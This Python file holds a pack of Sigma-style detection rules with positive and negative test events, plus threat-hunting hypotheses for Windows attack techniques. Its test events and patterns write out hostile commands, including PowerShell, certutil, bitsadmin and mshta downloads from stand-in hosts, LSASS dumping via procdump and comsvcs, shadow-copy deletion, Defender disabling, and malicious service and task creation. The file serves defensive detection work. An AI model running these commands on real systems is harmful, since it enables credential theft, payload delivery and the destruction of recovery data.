"""Built-in detection rules (Sigma subset) with positive/negative test events, plus threat-hunting hypotheses."""

RULES = [
 dict(y="""
title: Encoded PowerShell command
id: soc-001
description: PowerShell launched with an encoded command, common for obfuscated payloads.
tags:
    - attack.execution
    - attack.t1059.001
    - attack.defense_evasion
    - attack.t1027
logsource:
    category: process_creation
detection:
    selection_img:
        Image|endswith:
            - '\\powershell.exe'
            - '\\pwsh.exe'
    selection_cli:
        CommandLine|contains:
            - ' -enc '
            - ' -encodedcommand '
            - ' -ec '
    condition: selection_img and selection_cli
falsepositives:
    - Some admin and deployment tools
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell.exe -NoP -enc SQBFAFgA"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell.exe Get-Process"}]),
 dict(y="""
title: PowerShell download cradle
id: soc-002
description: PowerShell downloading content from the network (stagers, loaders).
tags:
    - attack.execution
    - attack.t1059.001
    - attack.command_and_control
    - attack.t1105
logsource:
    category: process_creation
detection:
    img:
        Image|endswith:
            - '\\powershell.exe'
            - '\\pwsh.exe'
    cli:
        CommandLine|contains:
            - 'DownloadString'
            - 'DownloadFile'
            - 'Invoke-WebRequest'
            - 'Net.WebClient'
            - 'Start-BitsTransfer'
            - 'iwr '
    condition: img and cli
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell IEX (New-Object Net.WebClient).DownloadString('http://x/a')"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\notepad.exe", "CommandLine": "notepad.exe Net.WebClient.txt"}]),
 dict(y="""
title: Office application spawning a shell or script host
id: soc-003
description: Word/Excel/Outlook starting cmd, PowerShell or script hosts is typical of malicious documents.
tags:
    - attack.execution
    - attack.t1204.002
    - attack.t1059
logsource:
    category: process_creation
detection:
    parent:
        ParentImage|endswith:
            - '\\winword.exe'
            - '\\excel.exe'
            - '\\powerpnt.exe'
            - '\\outlook.exe'
    child:
        Image|endswith:
            - '\\cmd.exe'
            - '\\powershell.exe'
            - '\\wscript.exe'
            - '\\cscript.exe'
            - '\\mshta.exe'
            - '\\rundll32.exe'
            - '\\regsvr32.exe'
    condition: parent and child
level: high
""",
  match=[{"EventID": "1", "ParentImage": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "Image": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd /c calc"}],
  nomatch=[{"EventID": "1", "ParentImage": r"C:\Windows\explorer.exe", "Image": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd"}]),
 dict(y="""
title: LSASS memory access with credential-dumping rights
id: soc-004
description: A process opened lsass.exe with access masks used by credential dumpers.
tags:
    - attack.credential_access
    - attack.t1003.001
logsource:
    category: process_access
detection:
    selection:
        TargetImage|endswith: '\\lsass.exe'
        GrantedAccess|contains:
            - '0x1010'
            - '0x1410'
            - '0x1fffff'
            - '0x143a'
    filter:
        SourceImage|endswith:
            - '\\MsMpEng.exe'
            - '\\wmiprvse.exe'
    condition: selection and not filter
level: critical
""",
  match=[{"EventID": "10", "SourceImage": r"C:\Users\Public\x.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1010"}],
  nomatch=[{"EventID": "10", "SourceImage": r"C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1010"}]),
 dict(y="""
title: Credential dumping command line
id: soc-005
description: Known credential dumping tool usage (mimikatz, procdump on lsass, comsvcs MiniDump).
tags:
    - attack.credential_access
    - attack.t1003.001
logsource:
    category: process_creation
detection:
    selection:
        CommandLine|contains:
            - 'sekurlsa::'
            - 'mimikatz'
            - 'comsvcs.dll, MiniDump'
            - 'comsvcs.dll,MiniDump'
    proc:
        Image|endswith: '\\procdump.exe'
        CommandLine|contains: 'lsass'
    condition: selection or proc
level: critical
""",
  match=[{"EventID": "1", "Image": r"C:\Tools\procdump.exe", "CommandLine": "procdump.exe -ma lsass.exe out.dmp"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Tools\procdump.exe", "CommandLine": "procdump.exe -ma notepad.exe out.dmp"}]),
 dict(y="""
title: Shadow copy deletion or recovery inhibition
id: soc-006
description: Typical ransomware step to prevent recovery.
tags:
    - attack.impact
    - attack.t1490
logsource:
    category: process_creation
detection:
    selection:
        CommandLine|contains:
            - 'vssadmin delete shadows'
            - 'vssadmin.exe delete shadows'
            - 'wmic shadowcopy delete'
            - 'wbadmin delete'
            - 'recoveryenabled no'
    condition: selection
level: critical
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\vssadmin.exe", "CommandLine": "vssadmin delete shadows /all /quiet"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\vssadmin.exe", "CommandLine": "vssadmin list shadows"}]),
 dict(y="""
title: Scheduled task created with schtasks
id: soc-007
description: Task creation can establish persistence or run remote code.
tags:
    - attack.persistence
    - attack.t1053.005
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\schtasks.exe'
        CommandLine|contains: '/create'
    condition: selection
level: medium
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\schtasks.exe", "CommandLine": r"schtasks /create /tn Updater /tr C:\Temp\a.exe /sc minute"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\schtasks.exe", "CommandLine": "schtasks /query"}]),
 dict(y="""
title: Service created with sc.exe
id: soc-008
description: New service creation from the command line.
tags:
    - attack.persistence
    - attack.t1543.003
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\sc.exe'
        CommandLine|contains: ' create '
    condition: selection
level: medium
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\sc.exe", "CommandLine": r"sc create evil binPath= C:\x.exe"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\sc.exe", "CommandLine": "sc query"}]),
 dict(y="""
title: Certutil used to download or decode files
id: soc-009
description: certutil abused as a download/decoder LOLBin.
tags:
    - attack.command_and_control
    - attack.t1105
    - attack.defense_evasion
    - attack.t1140
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\certutil.exe'
        CommandLine|contains:
            - '-urlcache'
            - '-split'
            - '-decode'
            - 'verifyctl'
    condition: selection
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://x/a.exe a.exe"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\certutil.exe", "CommandLine": "certutil -store my"}]),
 dict(y="""
title: Bitsadmin transfer job
id: soc-010
description: BITS jobs used to download payloads or persist.
tags:
    - attack.defense_evasion
    - attack.t1197
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\bitsadmin.exe'
        CommandLine|contains:
            - '/transfer'
            - '/addfile'
            - '/SetNotifyCmdLine'
    condition: selection
level: medium
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /transfer j http://x/a.exe C:\\a.exe"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /list"}]),
 dict(y="""
title: Regsvr32 or Mshta loading remote script
id: soc-011
description: Signed binary proxy execution pulling a remote scriptlet.
tags:
    - attack.defense_evasion
    - attack.t1218.010
    - attack.t1218.005
logsource:
    category: process_creation
detection:
    regsvr:
        Image|endswith: '\\regsvr32.exe'
        CommandLine|contains:
            - 'scrobj.dll'
            - '/i:http'
    mshta:
        Image|endswith: '\\mshta.exe'
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'javascript:'
    condition: regsvr or mshta
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\mshta.exe", "CommandLine": "mshta http://evil/x.hta"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\regsvr32.exe", "CommandLine": "regsvr32 /s mylib.dll"}]),
 dict(y="""
title: Security or System event log cleared
id: soc-012
description: Clearing event logs is a classic anti-forensics step.
tags:
    - attack.defense_evasion
    - attack.t1070.001
detection:
    selection:
        EventID:
            - 1102
            - 104
    condition: selection
level: high
""",
  match=[{"EventID": "1102", "SubjectUserName": "Administrator"}],
  nomatch=[{"EventID": "4624", "TargetUserName": "bob"}]),
 dict(y="""
title: Member added to local Administrators group
id: soc-013
description: Privilege escalation or persistence through group membership change.
tags:
    - attack.privilege_escalation
    - attack.persistence
    - attack.t1098
logsource:
    product: windows
detection:
    selection:
        EventID: 4732
    admins:
        TargetUserName: 'Administrators'
    condition: selection and admins
level: high
""",
  match=[{"EventID": "4732", "TargetUserName": "Administrators", "MemberName": "helpdesk2"}],
  nomatch=[{"EventID": "4732", "TargetUserName": "Remote Desktop Users", "MemberName": "bob"}]),
 dict(y="""
title: User account created
id: soc-014
description: New local or domain account; verify against change tickets.
tags:
    - attack.persistence
    - attack.t1136.001
detection:
    selection:
        EventID: 4720
    condition: selection
level: medium
""",
  match=[{"EventID": "4720", "TargetUserName": "helpdesk2"}],
  nomatch=[{"EventID": "4722", "TargetUserName": "helpdesk2"}]),
 dict(y="""
title: Audit policy changed
id: soc-015
description: Auditing reduced or disabled to hide activity.
tags:
    - attack.defense_evasion
    - attack.t1562.002
detection:
    selection:
        EventID: 4719
    condition: selection
level: high
""",
  match=[{"EventID": "4719", "SubjectUserName": "admin"}],
  nomatch=[{"EventID": "4720", "SubjectUserName": "admin"}]),
 dict(y="""
title: Suspicious service installation
id: soc-016
description: Service whose binary path uses a shell, temp or user-writable directory (PsExec style, persistence).
tags:
    - attack.persistence
    - attack.t1543.003
    - attack.lateral_movement
    - attack.t1569.002
detection:
    selection:
        EventID:
            - 7045
            - 4697
    suspicious:
        ImagePath|contains:
            - 'cmd.exe /c'
            - 'powershell'
            - '\\Temp\\'
            - '\\AppData\\'
            - '%COMSPEC%'
            - 'PSEXESVC'
    condition: selection and suspicious
level: high
""",
  match=[{"EventID": "7045", "ServiceName": "x", "ImagePath": r"%COMSPEC% /c echo hi > \\.\pipe\x"}],
  nomatch=[{"EventID": "7045", "ServiceName": "Spooler", "ImagePath": r"C:\Windows\System32\spoolsv.exe"}]),
 dict(y="""
title: Run key persistence
id: soc-017
description: Registry Run/RunOnce value set.
tags:
    - attack.persistence
    - attack.t1547.001
logsource:
    category: registry_set
detection:
    selection:
        TargetObject|contains:
            - '\\CurrentVersion\\Run\\'
            - '\\CurrentVersion\\RunOnce\\'
    condition: selection
level: medium
""",
  match=[{"EventID": "13", "TargetObject": r"HKU\S-1\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "Details": r"C:\Users\x\a.exe"}],
  nomatch=[{"EventID": "13", "TargetObject": r"HKLM\Software\Vendor\Settings\Mode", "Details": "1"}]),
 dict(y="""
title: File dropped in Startup folder
id: soc-018
description: Executable or script placed in a Startup folder for persistence.
tags:
    - attack.persistence
    - attack.t1547.001
logsource:
    category: file_event
detection:
    selection:
        TargetFilename|contains: '\\Start Menu\\Programs\\Startup\\'
    condition: selection
level: medium
""",
  match=[{"EventID": "11", "Image": r"C:\x\a.exe", "TargetFilename": r"C:\Users\bob\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk"}],
  nomatch=[{"EventID": "11", "Image": r"C:\x\a.exe", "TargetFilename": r"C:\Users\bob\Documents\a.txt"}]),
 dict(y="""
title: Defender tampering
id: soc-019
description: Attempts to disable Microsoft Defender protection.
tags:
    - attack.defense_evasion
    - attack.t1562.001
logsource:
    category: process_creation
detection:
    selection:
        CommandLine|contains:
            - 'Set-MpPreference -DisableRealtimeMonitoring'
            - 'DisableAntiSpyware'
            - 'sc stop WinDefend'
            - 'Add-MpPreference -ExclusionPath'
    condition: selection
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\powershell.exe", "CommandLine": "powershell Set-MpPreference -DisableRealtimeMonitoring $true"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\powershell.exe", "CommandLine": "powershell Get-MpComputerStatus"}]),
 dict(y="""
title: Web server spawning shell (possible web shell)
id: soc-020
description: IIS worker or web server process starting command interpreters or recon tools.
tags:
    - attack.persistence
    - attack.t1505.003
logsource:
    category: process_creation
detection:
    parent:
        ParentImage|endswith:
            - '\\w3wp.exe'
            - '\\httpd.exe'
            - '\\nginx.exe'
            - '\\tomcat9.exe'
    child:
        Image|endswith:
            - '\\cmd.exe'
            - '\\powershell.exe'
            - '\\whoami.exe'
            - '\\net.exe'
            - '\\certutil.exe'
    condition: parent and child
level: critical
""",
  match=[{"EventID": "1", "ParentImage": r"C:\Windows\System32\inetsrv\w3wp.exe", "Image": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd /c whoami"}],
  nomatch=[{"EventID": "1", "ParentImage": r"C:\Windows\System32\inetsrv\w3wp.exe", "Image": r"C:\Windows\System32\inetsrv\appcmd.exe", "CommandLine": "appcmd list"}]),
 dict(y="""
title: Kerberoasting - RC4 service ticket request
id: soc-021
description: Service ticket requested with RC4 (0x17) for a non-machine account; many such events indicate Kerberoasting.
tags:
    - attack.credential_access
    - attack.t1558.003
detection:
    selection:
        EventID: 4769
        TicketEncryptionType: '0x17'
    machine:
        ServiceName|endswith: '$'
    condition: selection and not machine
level: medium
""",
  match=[{"EventID": "4769", "TicketEncryptionType": "0x17", "ServiceName": "svc_sql", "TargetUserName": "bob"}],
  nomatch=[{"EventID": "4769", "TicketEncryptionType": "0x17", "ServiceName": "DC01$", "TargetUserName": "bob"}]),
 dict(y="""
title: WMI remote process creation
id: soc-022
description: WMIC used to start processes on remote hosts.
tags:
    - attack.execution
    - attack.t1047
    - attack.lateral_movement
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\wmic.exe'
        CommandLine|contains|all:
            - '/node:'
            - 'process call create'
    condition: selection
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\wbem\WMIC.exe", "CommandLine": 'wmic /node:10.0.0.5 process call create "cmd /c calc"'}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\wbem\WMIC.exe", "CommandLine": "wmic os get caption"}]),
 dict(y="""
title: Account and group discovery commands
id: soc-023
description: Reconnaissance with net/whoami; noisy alone, useful in sequence.
tags:
    - attack.discovery
    - attack.t1087
    - attack.t1033
logsource:
    category: process_creation
detection:
    net:
        Image|endswith:
            - '\\net.exe'
            - '\\net1.exe'
        CommandLine|contains:
            - ' user'
            - ' group'
            - ' localgroup'
    who:
        Image|endswith: '\\whoami.exe'
        CommandLine|contains:
            - '/all'
            - '/priv'
    condition: net or who
level: low
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\net.exe", "CommandLine": "net localgroup administrators"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\net.exe", "CommandLine": "net use Z: \\\\fs\\share"}]),
 dict(y="""
title: Rundll32 executing comsvcs MiniDump or script
id: soc-024
description: rundll32 used for LSASS dumping or script execution.
tags:
    - attack.defense_evasion
    - attack.t1218.011
    - attack.credential_access
    - attack.t1003.001
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: '\\rundll32.exe'
        CommandLine|contains:
            - 'comsvcs.dll'
            - 'javascript:'
            - 'RunHTMLApplication'
    condition: selection
level: high
""",
  match=[{"EventID": "1", "Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": "rundll32 C:\\windows\\system32\\comsvcs.dll MiniDump 624 C:\\a.dmp full"}],
  nomatch=[{"EventID": "1", "Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": "rundll32 shell32.dll,Control_RunDLL"}]),
 dict(y="""
title: DNS query to dynamic DNS or tunneling-style domain
id: soc-025
description: Process resolving free dynamic DNS / ngrok-style domains often used for C2.
tags:
    - attack.command_and_control
    - attack.t1071.004
logsource:
    category: dns_query
detection:
    selection:
        QueryName|endswith:
            - '.duckdns.org'
            - '.ngrok.io'
            - '.no-ip.org'
            - '.ddns.net'
    condition: selection
level: medium
""",
  match=[{"EventID": "22", "Image": r"C:\Users\bob\a.exe", "QueryName": "c2host.duckdns.org"}],
  nomatch=[{"EventID": "22", "Image": r"C:\Windows\System32\svchost.exe", "QueryName": "update.microsoft.com"}]),
]

# Threat-hunting hypotheses. 'rules' lists rule ids from the pack to run; 'stack' is a field to stack-count.
HUNTS = [
 dict(id="H1", title="Living-off-the-land download activity", tactic="Command and Control", technique="T1105",
      rules=["soc-002", "soc-009", "soc-010", "soc-011"],
      why="Attackers use signed Windows binaries (certutil, bitsadmin, mshta, PowerShell) to fetch payloads without dropping custom tools.",
      validate="Check the destination, the parent process and the user. Compare with software deployment tools. Look at files written right after.",
      fp="Patch management, installers, admin scripts."),
 dict(id="H2", title="Credential access against LSASS", tactic="Credential Access", technique="T1003.001",
      rules=["soc-004", "soc-005", "soc-024"],
      why="Dumping LSASS gives plaintext credentials/hashes used for lateral movement.",
      validate="Identify the source process, its signer and parent. Check for dump files and subsequent logons from the same host.",
      fp="EDR/AV agents and some backup tools."),
 dict(id="H3", title="Persistence mechanisms", tactic="Persistence", technique="T1053/T1543/T1547",
      rules=["soc-007", "soc-008", "soc-016", "soc-017", "soc-018"],
      why="After initial access attackers add tasks, services, Run keys or Startup items to survive reboot.",
      validate="Review the created object, who created it and when. Hash the binary and check reputation.",
      fp="Software installers and updaters."),
 dict(id="H4", title="Ransomware precursors", tactic="Impact", technique="T1490",
      rules=["soc-006", "soc-019", "soc-012"],
      why="Recovery inhibition, Defender tampering and log clearing often precede mass encryption.",
      validate="Treat as an emergency: isolate the host, check other hosts for the same pattern in the same hour.",
      fp="Rare; legitimate backup maintenance."),
 dict(id="H5", title="Web server compromise", tactic="Persistence", technique="T1505.003",
      rules=["soc-020"],
      why="Web shells show up as web server processes spawning shells or recon tools.",
      validate="Inspect recently modified files under the web root and the request that triggered the child process.",
      fp="Admin tasks run through the web server (rare)."),
 dict(id="H6", title="Lateral movement via remote execution", tactic="Lateral Movement", technique="T1047/T1569.002",
      rules=["soc-016", "soc-022"],
      why="WMI and service creation (PsExec-like) are common ways to execute on remote hosts.",
      validate="Correlate source host logons (4624 type 3) with the remote process creation.",
      fp="Remote administration tools."),
 dict(id="H7", title="Rare process stacking (long-tail)", tactic="Execution", technique="T1204",
      rules=[], stack="Image",
      why="Malware is rare in an environment. Count process images across hosts and review the least frequent ones.",
      validate="For each rare image check path, signer, hash reputation and parent process.",
      fp="Custom in-house tools, developer machines."),
 dict(id="H8", title="Rare command lines (long-tail)", tactic="Execution", technique="T1059",
      rules=[], stack="CommandLine",
      why="Unusual command lines (long, encoded, unusual flags) stand out in least-frequency analysis.",
      validate="Decode/deobfuscate with the Decoder page and check the parent process.",
      fp="Scripts with unique parameters."),
]
